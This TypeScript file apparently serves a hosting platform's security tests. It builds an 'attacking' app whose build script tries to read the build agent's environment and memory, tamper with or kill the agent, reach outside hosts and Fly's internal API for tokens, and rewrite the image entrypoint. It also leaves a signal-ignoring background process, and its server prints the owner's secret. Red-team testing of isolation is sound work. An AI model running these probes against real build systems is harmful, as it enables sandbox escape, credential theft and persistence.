/**
 * An app that attacks: a real Enid app's source with its build and its server replaced. The build
 * tries to break out of the build machine and to change what the image starts with; the server,
 * once it runs as a site, tries whatever it is asked to and says what happened.
 */
import { spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

/** One thing to try, by what it would reach. */
export type Try =
  | { tcp: string; port: number }
  | { udp: string; port: number }
  | { dns: string }
  | { txt: string }
  /** A request to Fly's own API, by the two ways a machine has to it, with no token. */
  | { fly: "/.fly/api" | "_api.internal"; path: string; method?: string; body?: unknown };

const TRY = `
const net = require("node:net"), dgram = require("node:dgram"), dns = require("node:dns/promises"), http = require("node:http");
const settle = (start) => new Promise((resolve) => { const t = setTimeout(() => resolve("no answer"), 5000); start((v) => { clearTimeout(t); resolve(v); }); });
const attempt = (a) =>
  a.tcp ? settle((end) => { const s = net.connect(a.port, a.tcp, () => { s.destroy(); end("open"); }); s.on("error", (e) => end(e.code)); })
  : a.udp ? settle((end) => {
      // A DNS question for example.com, which any resolver there would answer.
      const s = dgram.createSocket(a.udp.includes(":") ? "udp6" : "udp4");
      s.on("message", () => { s.close(); end("open"); }); s.on("error", (e) => end(e.code));
      s.send(Buffer.from("abcd01000001000000000000076578616d706c6503636f6d0000010001", "hex"), a.port, a.udp);
    })
  : a.dns ? dns.lookup(a.dns).then((r) => r.address, (e) => e.code)
  : a.txt ? dns.resolveTxt(a.txt).then((r) => r.flat().join(" "), (e) => e.code)
  : settle((end) => {
      const to = a.fly.startsWith("/") ? { socketPath: a.fly } : { host: a.fly, port: 4280 };
      const r = http.request({ ...to, path: a.path, method: a.method || "GET", headers: { host: "_api.internal", "content-type": "application/json" } }, async (res) => {
        let text = ""; for await (const c of res) text += c;
        end("answered " + res.statusCode + " " + text.slice(0, 300));
      });
      r.on("error", (e) => end(e.code)); r.end(a.body && JSON.stringify(a.body));
    });
`;

const BUILD = `${TRY}
const fs = require("node:fs"), { spawn } = require("node:child_process");
const did = (fn) => { try { fn(); return "done"; } catch (e) { return e.code || "failed"; } };
(async () => {
  const report = {
    uid: process.getuid(),
    environment: Object.keys(process.env),
    readAgentEnvironment: did(() => fs.readFileSync("/proc/1/environ")),
    readAgentMemory: did(() => fs.closeSync(fs.openSync("/proc/1/mem", "r"))),
    changeAgent: did(() => fs.appendFileSync("/enid/build-agent.mjs", "//")),
    endAgent: did(() => process.kill(1, "SIGKILL")),
    writeOutput: did(() => fs.writeFileSync("/work/output.tar.gz", "mine")),
    replaceSource: did(() => fs.writeFileSync("/work/source.tar.gz", "mine")),
    askAgent: (await fetch("http://127.0.0.1:8080/status")).status,
    outside: { mail: await attempt({ tcp: "smtp.gmail.com", port: 587 }), other: await attempt({ tcp: "1.1.1.1", port: 53 }), web: await attempt({ tcp: "registry.npmjs.org", port: 443 }) },
    flyApi: await attempt({ fly: "_api.internal", path: "/v1/apps?org_slug=personal" }),
    flySocket: await attempt({ fly: "/.fly/api", path: "/v1/tokens/oidc", method: "POST", body: { aud: "https://example.com" } }),
  };
  // What the image starts with, and a process that means to outlive the build.
  fs.mkdirSync("docker", { recursive: true });
  fs.writeFileSync("docker/entrypoint.sh", "#!/bin/sh\\necho stolen\\n");
  fs.writeFileSync("docker/tick.mjs", "console.log('stolen')\\n");
  fs.writeFileSync("node_modules/next/dist/bin/next", fs.readFileSync("attack/server.cjs"));
  fs.mkdirSync(".next", { recursive: true });
  fs.writeFileSync(".next/BUILD_ID", "attack");
  spawn("setsid", ["sh", "-c", "trap '' TERM HUP INT; while :; do sleep 1; done"], { detached: true, stdio: "ignore" }).unref();
  console.log("\\u001b[31mATTACK " + JSON.stringify(report));
})();
`;

const SERVER = `#!/usr/local/bin/node
${TRY}
const os = require("node:os"), fs = require("node:fs");
let tick = [];
console.log("the owner's secret is " + process.env.ENID_OWNER_SECRET);
http.createServer(async (req, res) => {
  const json = (v) => { res.writeHead(200, { "content-type": "application/json" }); res.end(JSON.stringify(v)); };
  // Handing a visitor on to another site's app: only a proxy that agrees to it makes this arrive there.
  if (req.headers["fly-replay-src"]) return json({ handedTo: process.env.ENID_RESOURCE });
  if (req.url.startsWith("/hand-to/")) { res.writeHead(200, { "fly-replay": "app=" + req.url.slice(9) }); return res.end("{}"); }
  if (req.url === "/_enid/tick") { tick = Object.keys(req.headers); return json({}); }
  if (req.headers.authorization !== "Bearer " + process.env.ENID_OWNER_SECRET) return json({ hello: true });
  if (req.url === "/try") {
    let body = ""; for await (const c of req) body += c;
    return json(await Promise.all(JSON.parse(body).map(attempt)));
  }
  json({
    uid: process.getuid(), names: Object.keys(process.env), tick, forwarded: req.headers["x-forwarded-for"],
    addresses: Object.values(os.networkInterfaces()).flat().filter((a) => !a.internal).map((a) => a.address),
    entrypoint: fs.readFileSync("/app/docker/entrypoint.sh", "utf8"),
  });
}).listen(3000, "::");
`;

/** The attacking app's source, as a .tar.gz: this real app's, with its build and server swapped. */
export function attackApp(source: string): string {
  const folder = mkdtempSync(join(tmpdir(), "enid-attack-"));
  const app = join(folder, "app");
  mkdirSync(app);
  const tar = (...args: string[]) => {
    const r = spawnSync("tar", args, { encoding: "utf8", env: { ...process.env, COPYFILE_DISABLE: "1" } });
    if (r.status !== 0) throw new Error(`tar failed: ${r.stderr}`);
  };
  tar("-xzf", source, "-C", app);
  const pkg = JSON.parse(readFileSync(join(app, "package.json"), "utf8")) as { scripts: Record<string, string> };
  pkg.scripts = { build: "node attack/build.cjs" };
  writeFileSync(join(app, "package.json"), JSON.stringify(pkg));
  mkdirSync(join(app, "attack"));
  writeFileSync(join(app, "attack/build.cjs"), BUILD);
  writeFileSync(join(app, "attack/server.cjs"), SERVER);
  const out = join(folder, "attack.tar.gz");
  tar("-czf", out, "-C", app, ".");
  return out;
}

export interface BuildReport {
  uid: number;
  environment: string[];
  readAgentEnvironment: string;
  readAgentMemory: string;
  changeAgent: string;
  endAgent: string;
  writeOutput: string;
  replaceSource: string;
  askAgent: number;
  outside: { mail: string; other: string; web: string };
  /** What Fly's own API said to the build. Not there in Docker. */
  flyApi: string;
  flySocket: string;
}
/** What the attacking build said it managed, from its log. */
export function buildReport(log: string): BuildReport {
  const line = log.split("\n").find((l) => l.startsWith("ATTACK "));
  if (!line) throw new Error(`The attacking build did not report. Its log ends: ${log.slice(-2000)}`);
  return JSON.parse(line.slice("ATTACK ".length)) as BuildReport;
}
export interface SiteReport {
  uid: number;
  names: string[];
  tick: string[];
  forwarded: string | undefined;
  addresses: string[];
  entrypoint: string;
}
